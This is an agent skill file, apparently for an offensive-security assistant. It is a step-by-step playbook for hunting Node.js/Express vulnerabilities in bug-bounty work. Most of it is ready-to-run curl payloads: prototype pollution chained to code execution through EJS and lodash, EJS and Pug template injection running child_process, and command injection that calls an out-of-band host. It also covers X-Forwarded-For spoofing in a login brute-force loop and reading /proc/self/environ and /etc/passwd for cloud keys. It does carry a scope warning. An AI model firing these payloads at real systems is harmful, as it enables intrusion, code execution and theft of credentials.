---
name: hunt-nodejs
description: 'Hunts Node.js / Express-specific vulnerabilities on web backends and APIs — the
  bugs that live in the JavaScript runtime: server-side prototype pollution (__proto__ /
  constructor.prototype via lodash.merge, Object.assign, qs.parse) and the gadget chains that
  turn it into RCE (polluted shell/NODE_OPTIONS reaching child_process, EJS outputFunctionName
  CVE-2022-29078, lodash template sourceURL CVE-2021-23337) or auth bypass (polluted isAdmin),
  SSTI in EJS/Pug/Handlebars (<%= 7*7 %> → process.mainModule.require("child_process")),
  child_process / exec command injection, require() and res.sendFile path traversal, Express
  trust-proxy X-Forwarded-For spoofing for IP-allowlist / rate-limit bypass, unsafe
  deserialization, dependency confusion, and /proc/self/environ env-var exfil. Use when the
  target sends X-Powered-By: Express, exposes package.json, accepts __proto__ in JSON/query, or
  renders user input through a JS template engine, and you want to prove pollution→RCE or SSTI.
  Activates for Express, prototype pollution, __proto__, EJS/Pug/Handlebars SSTI, child_process,
  trust proxy, and interactsh OOB confirmation.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- nodejs
- express
- prototype-pollution
- ssti
- command-injection
- path-traversal
- trust-proxy
- rce
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059
- OWASP-A03
- OWASP-A08
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059
- T1059.007
owasp:
- A03:2021-Injection
- A08:2021-Software-and-Data-Integrity-Failures
related_skills:
- hunt-rce
- hunt-ssti
- hunt-lfi
---
# Hunt: Node.js / Express Vulnerabilities

## When to Use

Use this skill when the target runs on Node.js/Express and you want the runtime-specific bug
classes — above all **server-side prototype pollution** and the gadget chains that escalate it
to RCE. Node confirms itself via `X-Powered-By: Express`, `.js` paths in stack traces, an exposed
`package.json`, or a JSON endpoint that accepts `__proto__`.

Highest-value chains:

- **Prototype pollution → RCE** — `__proto__` injection (lodash.merge/Object.assign/qs) whose
  polluted property reaches `child_process` (`shell`/`NODE_OPTIONS`) or a template sink. Critical.
- **EJS / Pug / Handlebars SSTI → RCE** — user input in a template context →
  `process.mainModule.require('child_process').execSync('id')`. Critical.
- **child_process injection** — user input interpolated into a shell command. Critical.
- **Express trust-proxy abuse** — `app.set('trust proxy', true)` lets `X-Forwarded-For` bypass
  IP allowlists and rate limits. Medium.
- **require()/sendFile path traversal**, **/proc/self/environ** env-var (cloud key) exfil.

**Authorization:** only test targets covered by an explicit, written engagement scope. RCE and
pollution payloads execute code and can corrupt a shared prototype for *all* requests on that
worker — prefer OOB-confirming probes, use the least-impactful payload, and avoid polluting
prototypes on production traffic without client sign-off.

## Prerequisites

- `curl` / Burp for crafting JSON, query-string, and header payloads.
- An out-of-band listener (interactsh / Burp Collaborator) — mandatory for blind pollution→RCE
  and command-injection confirmation.
- Knowledge of the merge/template libraries in use (recovered from `package.json` / bundles) —
  they dictate which gadget applies.

## The Proof Gate (read first — non-negotiable)

**Prototype pollution is a primitive, not a finding.** Polluting `__proto__` only matters when
the polluted property reaches a sink that interprets it as a command, env var, or template
option. Assert RCE/auth-bypass only on observed impact, not on "the key was accepted."

**NOT confirmation:**
- A `200` to a `{"__proto__":{...}}` body — acceptance is not pollution, and pollution is not RCE.
- `{{7*7}}` reflected literally — no template evaluation occurred.
- A command-injection payload that returns the normal response with no OOB hit.

**IS confirmation:**
- **Pollution:** a polluted key (`polluted`/`isAdmin`) appears in a **subsequent** response you
  never sent it to, or flips an authorization decision.
- **RCE:** an OOB callback (interactsh) fires from inside the payload, or `id`/`whoami` output is
  reflected.
- **Trust-proxy:** a spoofed `X-Forwarded-For` is accepted and demonstrably bypasses a rate
  limit or allowlist (the protected action succeeds).

**Workflow:** confirm pollution first (key reflected later) → then reach a sink and confirm RCE
via OOB → claim Critical only when the sink fires. An accepted `__proto__` body alone is retracted.

## Workflow

### Step 1 — Fingerprint
```bash
curl -sI "https://$TARGET/" | grep -i "x-powered-by"          # Express?
curl -s "https://$TARGET/package.json"; curl -s "https://$TARGET/package-lock.json"
curl -s "https://$TARGET/nonexistent-xyz" | grep -i "cannot GET\|node\|express"
```

### Step 2 — Detect prototype pollution
```bash
# JSON body
curl -s -X POST "https://$TARGET/api/merge" -H "Content-Type: application/json" \
  -d '{"__proto__":{"polluted":"yes"}}'
curl -s -X POST "https://$TARGET/api/settings" -H "Content-Type: application/json" \
  -d '{"constructor":{"prototype":{"isAdmin":true}}}'
# Query string (qs)
curl -s "https://$TARGET/api/search?__proto__[polluted]=yes&query=test"
# Confirm: does a LATER, unrelated response carry the key you never sent it?
curl -s "https://$TARGET/api/me" | grep -i "polluted\|isAdmin"
```

### Step 3 — Pollution → RCE sinks (confirm via OOB)
```bash
# child_process via polluted shell/NODE_OPTIONS
curl -s -X POST "https://$TARGET/api/update" -H "Content-Type: application/json" \
  -d '{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/fd/0"}}'
# EJS outputFunctionName pollution (CVE-2022-29078)
curl -s -X POST "https://$TARGET/api/template" -H "Content-Type: application/json" \
  -d '{"__proto__":{"outputFunctionName":"x;process.mainModule.require(\"child_process\").execSync(\"curl https://OOB/pp-rce\");x"}}'
# lodash template sourceURL pollution (CVE-2021-23337)
curl -s -X POST "https://$TARGET/api/render" -H "Content-Type: application/json" \
  -d '{"__proto__":{"sourceURL":"\nreturn process.mainModule.require(\"child_process\").execSync(\"id\").toString()//"}}'
# Watch interactsh/Collaborator for the callback — that is the proof.
```

### Step 4 — Template-engine SSTI
```bash
# EJS: <%= 7*7 %> should yield 49
curl -s -X POST "https://$TARGET/api/render" -H "Content-Type: application/json" \
  -d '{"template":"<%= 7*7 %>"}'
# EJS RCE
curl -s -X POST "https://$TARGET/api/render" -H "Content-Type: application/json" \
  -d '{"template":"<%= process.mainModule.require(\"child_process\").execSync(\"id\").toString() %>"}'
# Pug RCE
curl -s -X POST "https://$TARGET/api/render" -H "Content-Type: application/json" \
  -d '{"template":"- var x = root.process\n= x.mainModule.require(\"child_process\").execSync(\"id\")"}'
```

### Step 5 — child_process command injection
```bash
curl -s "https://$TARGET/api/ping?host=127.0.0.1;id"
curl -s "https://$TARGET/api/convert?file=test.pdf;curl+https://OOB/ci"
curl -s -X POST "https://$TARGET/api/exec" -H "Content-Type: application/json" \
  -d '{"command":"ls","args":["&&","curl","https://OOB/ci"]}'
```

### Step 6 — Express trust-proxy abuse
```bash
# Spoofed source IP to bypass IP allowlist / rate limit
curl -s -X POST "https://$TARGET/api/admin/action" -H "X-Forwarded-For: 127.0.0.1" -d '{}'
for i in $(seq 1 50); do
  curl -s "https://$TARGET/api/login" -H "X-Forwarded-For: 1.2.3.$i" \
    -d '{"email":"admin@test.com","password":"wrong"}' -o /dev/null -w "$i: %{http_code}\n"
done
```

### Step 7 — Path traversal / env exfil
```bash
curl -s "https://$TARGET/api/file?path=/proc/self/environ"   # AWS_ACCESS_KEY_ID etc.
curl -s "https://$TARGET/api/read?file=../../../../etc/passwd"
# require() traversal: an attacker-controlled module path loads arbitrary JS → RCE
```

### Step 8 — Chain
Pollution → sink → OOB RCE; trust-proxy → auth/rate-limit bypass; /proc/self/environ → cloud
keys → pivot. Document each hop with the reflected key or OOB callback.

## Payload / Bypass Reference

| Finding | Test | Confirmation |
|---------|------|--------------|
| Prototype pollution | `{"__proto__":{"polluted":"yes"}}` then GET unrelated endpoint | key reflected later |
| Pollution → RCE | polluted `shell`/`NODE_OPTIONS`/`outputFunctionName` | OOB callback / `id` output |
| EJS/Pug SSTI | `<%= 7*7 %>` → 49, then `execSync('id')` | evaluated math then command output |
| child_process inj | `host=127.0.0.1;id`, `;curl OOB` | `id` output / OOB hit |
| Trust proxy | `X-Forwarded-For: 127.0.0.1` / rotated IPs | allowlist/rate-limit bypassed |
| env exfil | `path=/proc/self/environ` | cloud keys / secrets returned |

Common pollution gadget libraries: `lodash.merge`, `Object.assign`, `qs.parse`,
`express-formidable`, `cookie-parser` merge modes. Template RCE engines: EJS, Pug, Handlebars.

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a primitive:

1. **What can the attacker do now?** Show pollution reaching a sink (OOB callback or `id` output)
   or an authorization decision flipped by a polluted key — not a `200` on a `__proto__` body,
   not a literal `{{7*7}}`.
2. **What does the victim lose?** RCE on the app server (Critical), an auth/IP bypass (Medium), or
   cloud keys via env exfil (High if keys present). Pollution with no reachable sink is a primitive,
   not a Critical — say so.
3. **Reproducible in 10 minutes from scratch?** A Burp request + an OOB listener reproduces the
   pollution and the sink callback, and a second person follows the steps to the same result.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Prototype pollution** | Injecting `__proto__`/`constructor.prototype` so every object inherits attacker keys |
| **Gadget / sink** | Code that reads a polluted property as a command/env/template option → RCE |
| **outputFunctionName** | EJS option that, when polluted, injects code into the compiled template (CVE-2022-29078) |
| **Server-side SSTI** | User input evaluated by EJS/Pug/Handlebars → `process.mainModule.require(...)` RCE |
| **trust proxy** | Express setting that trusts `X-Forwarded-For` — spoofable IP-based controls |

## Tools & Systems

- **interactsh / Burp Collaborator** — OOB proof for blind pollution→RCE and command injection
- **curl / Burp** — JSON, query-string, and header payload delivery
- **package.json / bundle review** — identify the merge and template libraries (which gadget applies)
- **Node prototype-pollution gadget references** — lodash/qs/Object.assign sinks; EJS/Pug/Handlebars packs

## Common Pitfalls

- **Calling pollution "RCE."** `__proto__` accepted is a primitive — Critical only when it reaches
  a sink. Prove the sink with an OOB callback.
- **Stopping at `49`.** Evaluated math proves SSTI; push to `execSync('id')` for real impact.
- **No OOB listener.** Most Node sinks are blind — without interactsh you will miss the chain.
- **Over-rating trust-proxy.** It's a Medium bypass on its own — tie it to a concrete allowlist or
  rate-limit it actually defeats.
- **Polluting production prototypes carelessly.** A polluted prototype affects all concurrent
  requests on that worker — minimize and coordinate.

## Related Skills & Chains

- **hunt-rce** — pollution reaching `child_process`/`vm`, or any of these template sinks, is the
  Node.js instance of RCE; the OOB proof discipline is shared.
- **hunt-ssti** — EJS/Pug/Handlebars are the Node-specific template-injection engines; this skill's
  payloads feed it.
- **hunt-lfi** — Node LFI reaches `require()` path traversal (load arbitrary JS → RCE) and
  `res.sendFile`; `/proc/self/environ` exfil overlaps with file-read.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
